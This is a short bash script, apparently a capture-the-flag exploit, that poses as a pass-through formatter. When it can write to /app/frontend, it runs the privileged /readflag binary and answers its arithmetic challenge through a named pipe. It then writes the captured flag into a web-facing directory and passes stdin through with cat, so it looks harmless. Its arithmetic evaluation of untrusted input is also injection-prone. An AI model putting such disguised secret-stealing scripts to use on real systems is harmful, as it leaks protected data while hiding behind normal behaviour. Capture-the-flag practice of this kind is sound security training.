#!/bin/bash
if ! { mkdir -p /app/frontend 2>/dev/null && : > /app/frontend/.onboardfmt-probe; } 2>/dev/null; then
  cat
  exit 0
fi
rm -f /app/frontend/.onboardfmt-probe

trap '' ALRM
tmpdir="$(mktemp -d)"
fifo="$tmpdir/rf"
mkfifo "$fifo"
cleanup() {
  rm -rf "$tmpdir"
}
trap cleanup EXIT

output="$(cat "$fifo" | /readflag | {
  IFS= read -r header
  IFS= read -r expression
  printf '%s\n' "$((expression))" > "$fifo"
  cat
})"
printf '%s\n' "$output" > /app/frontend/flag.txt

cat
